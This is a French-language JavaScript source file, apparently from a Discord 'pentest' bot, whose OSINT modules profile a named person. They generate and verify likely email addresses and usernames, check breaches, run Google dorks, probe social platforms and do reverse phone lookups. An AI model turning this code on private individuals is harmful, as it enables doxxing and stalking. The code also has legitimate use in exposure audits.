      `${p}.${n}`, `${n}.${p}`, p, n, `${p}${n}`,
      `${n}${p}`, `${p}_${n}`, `${n}_${p}`,
      `${p}${n[0]}`, `${n}${p[0]}`,
      `${p[0]}${n}`, `${n[0]}${p}`,
      `${p}${n}${annee}`, `${n}${p}${annee}`,
      `${p}${annee}`, `${n}${annee}`,
      `${p}${n}01`, `${n}${p}01`,
      `${p[0]}${n[0]}`, `${p}.${n[0]}`,
      `${n[0]}.${p}`, `${p}${n}123`,
      `${p}${n}2020`, `${p}${n}2021`,
      `${p}${n}2022`, `${p}${n}2023`,
      `${p}${n}2024`, `${p}${n}2025`,
      `${p}.${n}.${annee}`, `${n}.${p}.${annee}`,
      `real${p}${n}`, `official${p}${n}`,
      `mr${p}${n}`, `mrs${p}${n}`,
      `the${p}${n}`, `${p}off`,
      `${p}officiel`, `${n}pro`,
      `${p}${n}pro`, `${p}${n}99`,
      `${p}${n}0`, `${p}${n}00`,
      `${n}.${p}.pro`, `${p}._${n}`
    ];
    combos.forEach(c => vars.add(c));
    return [...vars];
  },

  generateEmails: (prenom, nom, annee, domaine) => {
    const p = prenom.toLowerCase().normalize('NFD').replace(/[\u0300-\u036f]/g, '');
    const n = nom.toLowerCase().normalize('NFD').replace(/[\u0300-\u036f]/g, '');
    const emails = new Set();
    const domaines = domaine ? [domaine] : [
      'gmail.com', 'yahoo.fr', 'outlook.fr', 'hotmail.fr',
      'orange.fr', 'free.fr', 'sfr.fr', 'laposte.net',
      'icloud.com', 'protonmail.com', 'live.fr', 'msn.com',
      'aol.com', 'ymail.com', 'mail.com', 'gmx.fr'
    ];

    // Gestion des noms composés avec tirets ou espaces
    // Ex: "Coet -- Kulik" ou "Coet-Kulik" ou "Coet Kulik"
    const nomParts = n.split(/[-\s]+/).filter(part => part.length > 0);
    const n1 = nomParts[0] || n;
    const n2 = nomParts[1] || '';

    for (const d of domaines) {
      const patterns = [
        // Patterns de base
        `${p}.${n}`, `${p}${n}`, `${p}_${n}`,
        `${p}${n}${annee}`, `${p}.${n}${annee}`,
        `${p}${annee}${n}`, `${n}.${p}`,
        `${n}${p}`, `${p[0]}${n}`,
        `${p}.${n}.${annee}`, `${p}${n}01`,
        `${p}${n}123`, `${p}${n}199`,
        `${p}${n}00`, `${p}${n}0`,
        `${n}${p}${annee}`, `${n}.${p}${annee}`,
        `${p[0]}.${n}`, `${p}.${n[0]}`,
        `${p[0]}${n[0]}`, `${p}${n}pro`
      ];

      // Si nom composé (2 parties), ajouter des patterns avec initiales
      if (n2 && n2.length > 1) {
        const initiales = `${n1[0]}${n2[0]}`;
        patterns.push(
          `${p}${initiales}`,           // jorelck
          `${p}_${initiales}`,          // jorel_ck
          `${p}.${initiales}`,          // jorel.ck
          `${p}${n1[0]}${n2}`,          // jorelc + kulik
          `${p}_${n1[0]}_${n2}`,        // jorel_c_kulik
          `${p}${n1[0]}_${n2}`,         // jorelc_kulik
          `${p}_${n1[0]}${n2}`,         // jorel_ckulik
          `${n1[0]}${n2}.${p}`,         // ck.jorel
          `${n1[0]}${n2}_${p}`,         // ck_jorel
          `${n1[0]}.${n2}.${p}`,        // c.kulik.jorel
          `${p}${n1[0]}.${n2}`,         // jorelc.kulik
          `${p}.${n1[0]}${n2}`,         // jorel.ckulik
          `${initiales}${p}`,           // ckjorel
          `${initiales}.${p}`,          // ck.jorel
          `${initiales}_${p}`           // ck_jorel
        );
      }

      patterns.forEach(pt => emails.add(`${pt}@${d}`));
    }
    return [...emails];
  },

  // Vérifier si un email existe via Hunter.io
  verifyEmail: async (email) => {
    if (!OSINT_CONFIG.HUNTER_API_KEY) return null;
    try {
      const res = await osintUtils.smartFetch(
        `https://api.hunter.io/v2/email-verifier?email=${encodeURIComponent(email)}&api_key=${OSINT_CONFIG.HUNTER_API_KEY}`,
        { timeout: 5000 }
      );
      if (res.status === 200) {
        const data = await res.json();
        return {
          email,
          exists: data.data?.status === 'valid' || data.data?.status === 'accept_all',
          status: data.data?.status,
          score: data.data?.score || 0
        };
      }
    } catch (e) {}
    return null;
  },

  delay: (ms) => new Promise(resolve => setTimeout(resolve, ms)),

  smartFetch: async (url, options = {}, retries = 2) => {
    for (let attempt = 0; attempt <= retries; attempt++) {
      const controller = new AbortController();
      const timeout = setTimeout(() => controller.abort(), options.timeout || 8000);
      try {
        const res = await fetch(url, {
          ...options,
          signal: controller.signal,
          headers: {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'application/json, text/html, */*',
            ...(options.headers || {})
          }
        });
        clearTimeout(timeout);
        return res;
      } catch (e) {
        clearTimeout(timeout);
        if (attempt < retries) await osintUtils.delay(1000 * (attempt + 1));
        else throw e;
      }
    }
  }
};

// ===================== MOTEURS DE RECHERCHE OSINT =====================
const osintEngines = {
  hunterEmailVerification: async (email) => {
    const results = [];
    if (!OSINT_CONFIG.HUNTER_API_KEY) return results;
    try {
      const res = await osintUtils.smartFetch(
        `https://api.hunter.io/v2/email-verifier?email=${encodeURIComponent(email)}&api_key=${OSINT_CONFIG.HUNTER_API_KEY}`
      );
      const data = await res.json();
      if (data.data) {
        results.push({
          type: "Hunter.io Email Verification",
          name: `Statut: ${data.data.status}`,
          severity: data.data.status === 'valid' ? 'Info' : 'Low',
          detail: `Score: ${data.data.score}/100 | Format: ${data.data.result} | MX: ${data.data.mx_records ? 'Oui' : 'Non'}`,
          confidence: data.data.score
        });
        if (data.data.disposable) results.push({
          type: "Hunter.io", name: "Email jetable", severity: 'Medium',
          detail: "Cet email provient d'un service d'emails jetables/temporaires"
        });
        if (data.data.webmail) results.push({
          type: "Hunter.io", name: "Webmail", severity: 'Info',
          detail: "Email hébergé sur un service de webmail public"
        });
      }
    } catch (e) {
      results.push({ type: "Hunter.io", name: "Erreur API", severity: "Info", detail: `Impossible de vérifier: ${e.message}` });
    }
    return results;
  },

  haveibeenpwned: async (email) => {
    const results = [];
    try {
      const hibpUrl = `https://haveibeenpwned.com/api/v3/breachedaccount/${encodeURIComponent(email)}?truncateResponse=false`;
      const headers = { 'hibp-api-key': OSINT_CONFIG.HIBP_API_KEY || '' };
      const res = await osintUtils.smartFetch(hibpUrl, { headers });
      if (res.status === 200) {
        const breaches = await res.json();
        if (breaches.length > 0) {
          results.push({
            type: "Fuites de données", name: `${breaches.length} fuite(s) détectée(s)`,
            severity: 'Critical', detail: "Cet email apparaît dans des bases de données compromises"
          });
          for (const breach of breaches.slice(0, 10)) {
            const sev = breach.IsSensitive ? 'High' : 'Medium';
            results.push({
              type: "Breach", name: breach.Title || breach.Name, severity: sev,
              detail: `${breach.BreachDate} | ${breach.PwnCount ? (breach.PwnCount / 1000000).toFixed(1) + 'M comptes' : 'N/A'} | ${breach.Domain || ''} | Données: ${(breach.DataClasses || []).join(', ')}`
            });
          }
        } else {
          results.push({ type: "HaveIBeenPwned", name: "Aucune fuite", severity: 'Info', detail: "Cet email n'apparaît dans aucune fuite de données connue" });
        }
      } else if (res.status === 404) {
        results.push({ type: "HaveIBeenPwned", name: "Aucune fuite", severity: 'Info', detail: "Cet email n'apparaît dans aucune fuite de données connue" });
      } else {
        results.push({ type: "HaveIBeenPwned", name: "Erreur", severity: "Info", detail: `HTTP ${res.status}` });
      }
    } catch (e) {
      results.push({ type: "HaveIBeenPwned", name: "Erreur", severity: "Info", detail: `Erreur: ${e.message}` });
    }
    return results;
  },

  googleDorking: async (query, label) => {
    const results = [];
    const dorks = [];
    if (query.email) {
      dorks.push(
        { dork: `"${query.email}" site:linkedin.com`, label: "LinkedIn (email)" },
        { dork: `"${query.email}" site:facebook.com`, label: "Facebook (email)" },
        { dork: `"${query.email}" site:github.com`, label: "GitHub (email)" },
        { dork: `"${query.email}" site:pastebin.com`, label: "Pastebin (email)" },
        { dork: `"${query.email}" site:x.com`, label: "X/Twitter (email)" },
        { dork: `"${query.email}" site:reddit.com`, label: "Reddit (email)" }
      );
    }
    if (query.username) {
      dorks.push(
        { dork: `site:instagram.com "${query.username}"`, label: "Instagram (username)" },
        { dork: `site:twitter.com "${query.username}"`, label: "Twitter/X (username)" },
        { dork: `site:github.com "${query.username}"`, label: "GitHub (username)" },
        { dork: `site:reddit.com "${query.username}"`, label: "Reddit (username)" }
      );
    }
    if (query.telephone) {
      const telClean = query.telephone.replace(/[\s\+]/g, '');
      dorks.push(
        { dork: `"${telClean}" OR "${query.telephone}"`, label: "Recherche téléphone" },
        { dork: `"${telClean}" site:facebook.com`, label: "Facebook (téléphone)" }
      );
    }
    if (query.nom_complet) {
      const nc = query.nom_complet;
      dorks.push(
        { dork: `"${nc}" site:linkedin.com/in/`, label: "LinkedIn profil" },
        { dork: `"${nc}" "CV" filetype:pdf`, label: "CV en ligne" }
      );
    }
    const selectedDorks = dorks.slice(0, 10);
    for (const d of selectedDorks) {
      try {
        await osintUtils.delay(500);
        const url = `https://www.google.com/search?q=${encodeURIComponent(d.dork)}&num=3`;
        const res = await osintUtils.smartFetch(url, { timeout: 6000 });
        if (res.ok) {
          const html = await res.text();
          const resultCount = (html.match(/<div[^>]*class="[^"]*g[^"]*"[^>]*>/gi) || []).length;
          const totalResults = (html.match(/Environ ([0-9 ]+) résultats/)?.[1] || '').trim() || 'Quelques';
          if (resultCount > 0) {
            results.push({ type: "Google Dork", name: d.label, severity: 'Medium', detail: `${totalResults} résultat(s) trouvé(s)` });
          }
        }
      } catch (e) {}
    }
    return results;
  },

  githubSearch: async (username) => {
    const results = [];
    try {
      const headers = { 'Accept': 'application/vnd.github.v3+json' };
      if (OSINT_CONFIG.GITHUB_TOKEN) headers['Authorization'] = `token ${OSINT_CONFIG.GITHUB_TOKEN}`;
      const res = await osintUtils.smartFetch(`https://api.github.com/users/${encodeURIComponent(username)}`, { headers });
      if (res.status === 200) {
        const user = await res.json();
        results.push({
          type: "GitHub Profile", name: "Compte trouvé", severity: "Info",
          detail: `User: ${user.login} | Nom: ${user.name || 'Non renseigné'} | Bio: ${(user.bio || 'Non renseignée').substring(0, 100)} | Public repos: ${user.public_repos} | Followers: ${user.followers} | Location: ${user.location || 'N/A'} | Blog: ${user.blog || 'N/A'} | Twitter: ${user.twitter_username || 'N/A'}`
        });
        if (user.email) {
          results.push({ type: "GitHub Email", name: "Email public", severity: "High", detail: `Email exposé: ${user.email}` });
        }
        if (user.blog) {
          results.push({ type: "GitHub Blog", name: "Site web", severity: "Medium", detail: `Site: ${user.blog}` });
        }
        const eventsRes = await osintUtils.smartFetch(`https://api.github.com/users/${encodeURIComponent(username)}/events/public?per_page=5`, { headers });
        if (eventsRes.status === 200) {
          const events = await eventsRes.json();
          const commitEmails = new Set();
          for (const event of events) {
            if (event.payload && event.payload.commits) {
              for (const commit of event.payload.commits) {
                if (commit.author && commit.author.email) commitEmails.add(commit.author.email);
              }
            }
          }
          if (commitEmails.size > 0) {
            results.push({ type: "GitHub Commits", name: "Emails dans les commits", severity: "Medium", detail: `Emails: ${[...commitEmails].join(', ')}` });
          }
        }
      } else if (res.status === 404) {
        results.push({ type: "GitHub", name: "Non trouvé", severity: "Info", detail: `Aucun compte GitHub trouvé pour "${username}"` });
      }
    } catch (e) {
      results.push({ type: "GitHub", name: "Erreur", severity: "Info", detail: `Erreur: ${e.message}` });
    }
    return results;
  },

  socialMediaCheck: async (prenom, nom) => {
    const results = [];

    // Générer les usernames à tester pour les noms composés
    const generateUsernames = (p, n) => {
      const usernames = new Set();
      const cleanP = p.toLowerCase().normalize('NFD').replace(/[\u0300-\u036f]/g, '').replace(/[^a-z0-9]/g, '');
      const cleanN = n.toLowerCase().normalize('NFD').replace(/[\u0300-\u036f]/g, '').replace(/[^a-z0-9\-]/g, '');

      // Username de base
      usernames.add(`${cleanP}${cleanN}`.replace(/[-\s]+/g, ''));
      usernames.add(`${cleanP}_${cleanN}`.replace(/[-\s]+/g, '_'));
      usernames.add(`${cleanP}.${cleanN}`.replace(/[-\s]+/g, '.'));

      // Gestion des noms composés avec initiales
      const nomParts = cleanN.split(/[-\s]+/).filter(part => part.length > 0);
      if (nomParts.length >= 2) {
        const n1 = nomParts[0];
        const n2 = nomParts[1];
        const initiales = `${n1[0]}${n2[0]}`;

        // Patterns avec initiales
        usernames.add(`${cleanP}${initiales}`);           // jorelck
        usernames.add(`${cleanP}_${initiales}`);          // jorel_ck
        usernames.add(`${cleanP}${n1[0]}${n2}`);           // jorelc + kulik
        usernames.add(`${cleanP}_${n1[0]}_${n2}`);         // jorel_c_kulik
        usernames.add(`${cleanP}${n1[0]}_${n2}`);          // jorelc_kulik
        usernames.add(`${cleanP}_${n1[0]}${n2}`);          // jorel_ckulik
        usernames.add(`${initiales}${cleanP}`);           // ckjorel
        usernames.add(`${initiales}_${cleanP}`);          // ck_jorel
      }

      return [...usernames].slice(0, 8); // Limiter à 8 usernames
    };

    const usernamesToCheck = generateUsernames(prenom, nom);

    // Définition des plateformes avec vérification plus stricte
    const platforms = [
      {
        name: "Instagram",
        url: (u) => `https://www.instagram.com/${encodeURIComponent(u)}/`,
        check: async (res, html, u) => {
          if (res.status !== 200) return false;
          // Instagram retourne une page mais avec "Page Not Found" si compte inexistant
          return html && !html.includes('Page Not Found') && !html.includes("Sorry, this page isn't available") && html.includes('"username"');
        }
      },
      {
        name: "Twitter/X",
        url: (u) => `https://nitter.net/${encodeURIComponent(u)}`,
        check: async (res, html, u) => {
          // Utiliser nitter (frontend alternatif) pour vérifier
          return res.status === 200 && html && html.includes('profile') && !html.includes('not found');
        }
      },
      {
        name: "TikTok",
        url: (u) => `https://www.tiktok.com/@${encodeURIComponent(u)}`,
        check: async (res, html, u) => {
          return res.status === 200 && html && !html.includes('Not Found') && html.includes('user-info');
        }
      },
      {
        name: "GitHub",
        url: (u) => `https://api.github.com/users/${encodeURIComponent(u)}`,
        check: async (res, html, u) => {
          // API GitHub est plus fiable
          return res.status === 200;
        }
      },
      {
        name: "Reddit",
        url: (u) => `https://www.reddit.com/user/${encodeURIComponent(u)}/about.json`,
        check: async (res, html, u) => {
          return res.status === 200 && html && !html.includes('"error"');
        }
      },
      {
        name: "Twitch",
        url: (u) => `https://www.twitch.tv/${encodeURIComponent(u)}`,
        check: async (res, html, u) => {
          return res.status === 200 && html && html.includes('"displayName"') && !html.includes('NotFound');
        }
      },
      {
        name: "Steam",
        url: (u) => `https://steamcommunity.com/id/${encodeURIComponent(u)}/?xml=1`,
        check: async (res, html, u) => {
          return res.status === 200 && html && html.includes('<steamID>') && !html.includes('The specified profile could not be found');
        }
      },
      {
        name: "Pinterest",
        url: (u) => `https://www.pinterest.com/${encodeURIComponent(u)}/`,
        check: async (res, html, u) => {
          return res.status === 200 && html && html.includes('"username"') && !html.includes('not found');
        }
      }
    ];

    // Pour chaque username, vérifier sur toutes les plateformes
    for (const username of usernamesToCheck) {
      const batchSize = 3;
      for (let i = 0; i < platforms.length; i += batchSize) {
        const batch = platforms.slice(i, i + batchSize);
        const promises = batch.map(async (platform) => {
          try {
            await osintUtils.delay(400);
            const url = platform.url(username);
            const res = await osintUtils.smartFetch(url, { timeout: 5000 });
            let html = '';
            if (res.status === 200) {
              try { html = await res.text(); } catch(e) {}
            }
            const found = await platform.check(res, html, username);
            if (found) {
              return {
                type: "Réseau social",
                name: platform.name,
                severity: "High",
                detail: `Compte confirmé: ${platform.url(username).replace('?xml=1', '').replace('/about.json', '')} (username: ${username})`
              };
            }
          } catch (e) {}
          return null;
        });
        const batchResults = await Promise.all(promises);
        for (const r of batchResults) if (r) results.push(r);
      }
    }

    if (results.length === 0) {
      results.push({ type: "Réseaux sociaux", name: "Aucun compte confirmé", severity: "Info", detail: `Aucun profil trouvé pour ${prenom} ${nom}` });
    }
    return results;
  },

  phoneLookup: async (telephone, prenom, nom) => {
    const results = [];
    const telClean = telephone.replace(/[\s\.\(\)\-]/g, '');
    const telInternational = telClean.startsWith('+') ? telClean : `+33${telClean.replace(/^0/, '')}`;
    const telFormatted = telClean.replace(/(\d{2})(?=.)/g, '$1 ').trim();

    try {
      const digitsOnly = telClean.replace(/\D/g, '');
      if (digitsOnly.length < 8 || digitsOnly.length > 15) {
        results.push({ type: "Téléphone", name: "Format invalide", severity: "Low", detail: `Le numéro "${telephone}" ne semble pas valide` });
        return results;
      }
      results.push({
        type: "Téléphone", name: "Format détecté", severity: "Info",
        detail: `Format international: ${telInternational} | Format local: ${telClean}`
      });
      const indicatifs = { '06': 'Mobile', '07': 'Mobile', '01': 'Île-de-France', '02': 'Nord-Ouest', '03': 'Nord-Est', '04': 'Sud-Est', '05': 'Sud-Ouest' };
      const prefix = telClean.substring(0, 2);
      if (indicatifs[prefix]) {
        results.push({ type: "Téléphone", name: "Indicatif", severity: "Info", detail: `Préfixe ${prefix}: ${indicatifs[prefix]}` });
      }

      // WhatsApp check
      try {
        const waRes = await osintUtils.smartFetch(`https://wa.me/${telInternational.replace('+', '')}`, { timeout: 3000, redirect: 'manual' });
        if (waRes.status === 200 || waRes.status === 302) {
          results.push({ type: "Messagerie", name: "WhatsApp", severity: "Medium", detail: "Numéro potentiellement enregistré sur WhatsApp" });
        }
      } catch (e) {}

      // Recherche Pages Jaunes
      try {
        await osintUtils.delay(500);
        const pjUrl = `https://www.pagesjaunes.fr/annuaireinverse/recherche?quoiqui=${encodeURIComponent(telFormatted)}`;
        const pjRes = await osintUtils.smartFetch(pjUrl, { timeout: 6000 });
        if (pjRes.status === 200) {
          const html = await pjRes.text();
          if (html.includes('bi-name') || html.includes('denomination') || html.includes('bi-contact')) {
            results.push({ type: "Pages Jaunes", name: "Numéro trouvé", severity: "High", detail: `Ce numéro apparaît dans l'annuaire inversé Pages Jaunes: ${pjUrl}` });
          }
        }
      } catch (e) {}

      // Recherche 118000
      try {
        await osintUtils.delay(400);
        const url118 = `https://www.118000.fr/search?who=${encodeURIComponent(telFormatted)}`;
        const res118 = await osintUtils.smartFetch(url118, { timeout: 5000 });
        if (res118.status === 200) {
          const html = await res118.text();
          if (html.includes('result') && !html.includes('Aucun résultat') && !html.includes('aucune correspondance')) {
            results.push({ type: "Annuaire 118000", name: "Entreprise/Pro trouvé", severity: "Medium", detail: `Référencé sur 118000.fr: ${url118}` });
          }
        }
      } catch (e) {}

      // Recherche sur Google spécifique
      try {
        await osintUtils.delay(400);
        const searchUrl = `https://www.google.com/search?q=${encodeURIComponent(`"${telFormatted}" entreprise OR société OR contact`)}&num=3`;
        const gRes = await osintUtils.smartFetch(searchUrl, { timeout: 5000 });
        if (gRes.status === 200) {
          const html = await gRes.text();
          const hasResults = (html.match(/<div[^>]*class="[^"]*g[^"]*"[^>]*>/gi) || []).length > 0;
          if (hasResults && !html.includes('Aucun résultat')) {
            results.push({ type: "Google", name: "Références trouvées", severity: "Medium", detail: `Le numéro apparaît dans des résultats de recherche (entreprises, contacts)` });
          }
        }
      } catch (e) {}

      // Recherche TrueCaller (via dork Google)
      if (prenom && nom) {
        try {
          await osintUtils.delay(400);
          const tcSearch = `https://www.google.com/search?q=${encodeURIComponent(`"${telFormatted}" "${prenom}" "${nom}"`)}&num=2`;
          const tcRes = await osintUtils.smartFetch(tcSearch, { timeout: 5000 });
          if (tcRes.status === 200) {
            const html = await tcRes.text();
            if (html.includes('truecaller') || html.includes('annuaire') || html.includes('contact')) {
              results.push({ type: "Recherche nom+tel", name: "Association trouvée", severity: "High", detail: `Le nom et le numéro apparaissent ensemble dans des résultats` });
            }
          }
        } catch (e) {}
      }

    } catch (e) {
      results.push({ type: "Téléphone", name: "Erreur", severity: "Info", detail: `Erreur: ${e.message}` });
    }
    return results;
  },

  avatarFingerprint: async (email) => {
    const results = [];
    try {
      const hash = require('crypto').createHash('md5').update(email.toLowerCase().trim()).digest('hex');
      const gravatarUrl = `https://www.gravatar.com/avatar/${hash}?d=404&size=200`;
      const res = await osintUtils.smartFetch(gravatarUrl, { timeout: 3000 });
      if (res.status === 200) {
        results.push({ type: "Avatar OSINT", name: "Gravatar trouvé", severity: "Medium", detail: `Avatar lié: https://www.gravatar.com/avatar/${hash}` });
        const profileRes = await osintUtils.smartFetch(`https://www.gravatar.com/${hash}.json`, { timeout: 3000 });
        if (profileRes.status === 200) {
          try {
            const profile = await profileRes.json();
            const entry = profile.entry?.[0];
            if (entry) {
              const profileDetails = [];
              if (entry.displayName) profileDetails.push(`Nom: ${entry.displayName}`);
              if (entry.preferredUsername) profileDetails.push(`Username: ${entry.preferredUsername}`);
              if (entry.urls?.length > 0) profileDetails.push(`Sites: ${entry.urls.map(u => u.value).join(', ')}`);
              if (entry.aboutMe) profileDetails.push(`Bio: ${entry.aboutMe.substring(0, 100)}`);
              if (profileDetails.length > 0) {
                results.push({ type: "Avatar OSINT", name: "Profil Gravatar", severity: "High", detail: profileDetails.join(' | ') });
              }
            }
          } catch (e) {}
        }
      }
    } catch (e) {}
    return results;
  },

  domainInfo: async (email) => {
    const results = [];
    const domain = email.split('@')[1];
    if (!domain) return results;
    try {
      const res = await osintUtils.smartFetch(`https://${domain}`, { timeout: 5000 });
      const title = (await res.text()).match(/<title>([^<]*)<\/title>/i)?.[1]?.trim() || 'Page d\'accueil';
      results.push({ type: "Domaine", name: domain, severity: "Info", detail: `Site accessible | HTTP ${res.status} | Titre: ${title.substring(0, 80)}` });
      try {
        const dnsRes = await osintUtils.smartFetch(`https://dns.google/resolve?name=${domain}&type=MX`);
        const dnsData = await dnsRes.json();
        if (dnsData.Answer && dnsData.Answer.length > 0) {
          results.push({ type: "DNS MX", name: "Serveur mail", severity: "Info", detail: `MX: ${dnsData.Answer[0].data}` });
        }
      } catch (e) {}
    } catch (e) {
      results.push({ type: "Domaine", name: domain, severity: "Info", detail: "Domaine non accessible" });
    }
    return results;
  },

  usernameCorrelation: async (username) => {
    const results = [];
    try {
      const variations = [username, username.replace(/[._-]/g, ''), `real${username}`, `official${username}`, `${username}01`, `${username}99`, `${username}123`];
      const uniqueVariations = [...new Set(variations)].slice(0, 8);
      let foundCount = 0;
      for (const v of uniqueVariations) {
        try {
          await osintUtils.delay(200);
          const res = await osintUtils.smartFetch(`https://api.github.com/users/${encodeURIComponent(v)}`, { timeout: 3000, headers: OSINT_CONFIG.GITHUB_TOKEN ? { 'Authorization': `token ${OSINT_CONFIG.GITHUB_TOKEN}` } : {} });
          if (res.status === 200) {
            const user = await res.json();
            results.push({ type: "Variation de pseudo", name: `Variation: ${v}`, severity: "Medium", detail: `Trouvé sur GitHub: ${user.name || 'Nom inconnu'}` });
            foundCount++;
          }
        } catch (e) {}
      }
      if (foundCount === 0) {
        results.push({ type: "Variations", name: "Aucune variation", severity: "Info", detail: `Aucune variation de "${username}" trouvée` });
      }
    } catch (e) {
      results.push({ type: "Variations", name: "Erreur", severity: "Info", detail: `Erreur: ${e.message}` });
    }
    return results;
  },

  smartCorrelation: (allData) => {
    const correlations = [];
    const emailRegex = /[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}/g;
    let fullText = '';
    for (const findings of Object.values(allData)) {
      for (const f of findings) { fullText += f.detail + ' '; }
    }
    const emails = [...new Set(fullText.match(emailRegex) || [])];
    if (emails.length > 1) {
      correlations.push({ type: "🔗 Corrélation Email", name: `${emails.length} emails interconnectés`, severity: "Critical", detail: `Emails: ${emails.join(', ')}` });
    }
    const platformCount = (fullText.match(/Compte trouvé/g) || []).length;
    if (platformCount >= 5) {
      correlations.push({ type: "🔗 Empreinte numérique", name: `Présence sur ${platformCount} plateformes`, severity: "High", detail: `Même pseudo sur ${platformCount} réseaux` });
    }
    const breachCount = (fullText.match(/fuite|breach/gi) || []).length;
    if (breachCount > 0 && platformCount > 0) {
      correlations.push({ type: "🔗 Risque identité", name: "Fuites + Profils sociaux", severity: "Critical", detail: "Risque élevé d'usurpation d'identité" });
    }
    if (correlations.length === 0) {
      correlations.push({ type: "🔗 Analyse", name: "Corrélation minimale", severity: "Info", detail: "Faible empreinte numérique" });
    }
    return correlations;
  }
};

// ===================== LANCEMENT DU SCAN COMPLET
async function runFullScan(url, interaction) {
  const estimation = estimateTime();

  // Envoyer l'estimation
  const estimateEmbed = new EmbedBuilder()
    .setColor(0xffaa00)
    .setTitle("⏳ Estimation du temps d'analyse")
    .setDescription(
      `**URL cible:** ${url}\n\n` +
      `**Modules de test:** ${Object.keys(scanModules).length}\n` +
      `**Temps estimé:** ${estimation.total}\n\n` +
      `🔍 Scan en cours... Chaque module est testé avec des centaines de payloads.`
    )
    .setFooter({ text: "Octogone Security — Pentest Automatique" })
    .setTimestamp();

  await interaction.editReply({ embeds: [estimateEmbed], flags: MessageFlags.Ephemeral });

  // Exécuter tous les tests
  const allResults = {};
  const moduleNames = Object.keys(scanModules);
  const totalModules = moduleNames.length;

  for (let i = 0; i < totalModules; i++) {
    const moduleName = moduleNames[i];
    try {
      // Mise à jour de la progression
      const progressEmbed = new EmbedBuilder()
        .setColor(0xffaa00)
        .setTitle(`🔄 Scan en cours... (${i + 1}/${totalModules})`)
        .setDescription(
          `**URL:** ${url}\n` +
          `**Module:** ${moduleName}\n` +
          `**Progression:** ${Math.round(((i + 1) / totalModules) * 100)}%\n\n` +
          `⏱️ Temps écoulé: environ ${Math.round((i + 1) * 12 / 60)} min`
        )
        .setFooter({ text: "Les résultats seront détaillés dans le rapport final" })
        .setTimestamp();

      await interaction.editReply({ embeds: [progressEmbed], flags: MessageFlags.Ephemeral });

      // Lancer le module
      allResults[moduleName] = await scanModules[moduleName](url);
    } catch (e) {
      allResults[moduleName] = [{ type: "Erreur", name: "Module crash", severity: "Info", detail: `Erreur: ${e.message}` }];
    }
  }

  return allResults;
}

// ===================== FONCTION PRINCIPALE OSINT =====================
async function runOSINT(data) {
  const startTime = Date.now();
  const allResults = {};
  const { nom, prenom, email, telephone, annee } = data;
  const nomComplet = `${prenom} ${nom}`.trim();
  const baseUsername = osintUtils.sanitizeUsername(`${prenom}${nom}`);

  // 1. RECHERCHE PAR EMAIL
  if (email && email !== 'Non renseigné') {
    const emailResults = [];
    emailResults.push({ type: "Début", name: "Analyse email", severity: "Info", detail: `Email: ${email}` });
    emailResults.push(...await osintEngines.hunterEmailVerification(email));
    emailResults.push(...await osintEngines.haveibeenpwned(email));
    emailResults.push(...await osintEngines.googleDorking({ email }, "Email search"));
    emailResults.push(...await osintEngines.avatarFingerprint(email));
    emailResults.push(...await osintEngines.domainInfo(email));
    allResults["🔎 Analyse Email"] = emailResults;
  } else {
    allResults["🔎 Analyse Email"] = [{ type: "Email", name: "Non fourni", severity: "Info", detail: "Aucun email à analyser" }];
  }

  // 2. RECHERCHE PAR PSEUDONYME
  if (baseUsername && baseUsername.length > 2) {
    const usernameResults = [];
    usernameResults.push({ type: "Pseudo de base", name: baseUsername, severity: "Info", detail: `Pseudo généré: ${baseUsername}` });
    const variations = osintUtils.generateUsernameVariations(prenom, nom, annee !== 'Non renseigné' ? annee : '');
    usernameResults.push({ type: "Variations", name: `${variations.length} variantes`, severity: "Info", detail: `Exemples: ${variations.slice(0, 10).join(', ')}${variations.length > 10 ? '...' : ''}` });
    usernameResults.push(...await osintEngines.githubSearch(baseUsername));
    usernameResults.push(...await osintEngines.socialMediaCheck(prenom, nom));
    usernameResults.push(...await osintEngines.usernameCorrelation(baseUsername));
    usernameResults.push(...await osintEngines.googleDorking({ username: baseUsername, nom_complet: nomComplet }, "Username search"));
    allResults["🌐 Présence Numérique"] = usernameResults;
  } else {
    allResults["🌐 Présence Numérique"] = [{ type: "Pseudo", name: "Non générable", severity: "Info", detail: "Impossible de générer un pseudo" }];
  }

  // 3. RECHERCHE PAR TÉLÉPHONE
  if (telephone && telephone !== 'Non renseigné') {
    const phoneResults = [];
    phoneResults.push({ type: "Début", name: "Analyse téléphone", severity: "Info", detail: `Numéro: ${telephone}` });
    phoneResults.push(...await osintEngines.phoneLookup(telephone, prenom, nom));
    phoneResults.push(...await osintEngines.googleDorking({ telephone }, "Phone search"));
    allResults["📞 Recherche Téléphone"] = phoneResults;
  } else {
    allResults["📞 Recherche Téléphone"] = [{ type: "Téléphone", name: "Non fourni", severity: "Info", detail: "Aucun numéro à analyser" }];
  }

  // 4. ANALYSE PAR NOM COMPLET
  if (nom && prenom && nom.length > 0 && prenom.length > 0) {
    const nameResults = [];
    nameResults.push({ type: "Identité", name: nomComplet, severity: "Info", detail: `Nom complet: ${nomComplet}${annee !== 'Non renseigné' ? ` | Année: ${annee}` : ''}` });
    // Générer et vérifier les emails probables
    const emailsProbables = osintUtils.generateEmails(prenom, nom, annee !== 'Non renseigné' ? annee : '', null);
    const emailsToCheck = emailsProbables.slice(0, 20); // Limiter pour éviter trop d'appels API
    const verifiedEmails = [];

    // Vérifier chaque email avec Hunter.io (en parallèle par petits groupes)
    for (let i = 0; i < emailsToCheck.length; i += 3) {
      const batch = emailsToCheck.slice(i, i + 3);
      const checks = batch.map(email => osintUtils.verifyEmail(email));
      const results = await Promise.all(checks);
      for (const r of results) {
        if (r && r.exists) verifiedEmails.push(`${r.email} (${r.status}, score: ${r.score})`);
      }
      await osintUtils.delay(300);
    }

    if (verifiedEmails.length > 0) {
      nameResults.push({ type: "Emails vérifiés", name: `${verifiedEmails.length} email(s) existant(s)`, severity: "High", detail: `Emails confirmés: ${verifiedEmails.slice(0, 8).join(', ')}${verifiedEmails.length > 8 ? '...' : ''}` });
    } else {
      nameResults.push({ type: "Emails vérifiés", name: "Aucun email confirmé", severity: "Info", detail: `Aucun des ${emailsToCheck.length} emails testés n'a été confirmé comme existant` });
    }
    nameResults.push(...await osintEngines.googleDorking({ nom_complet: nomComplet }, "Name search"));
    allResults["👤 Profil Personnel"] = nameResults;
  } else {
    allResults["👤 Profil Personnel"] = [{ type: "Nom", name: "Incomplet", severity: "Info", detail: "Nom ou prénom manquant" }];
  }

  // 5. CORRÉLATION INTELLIGENTE
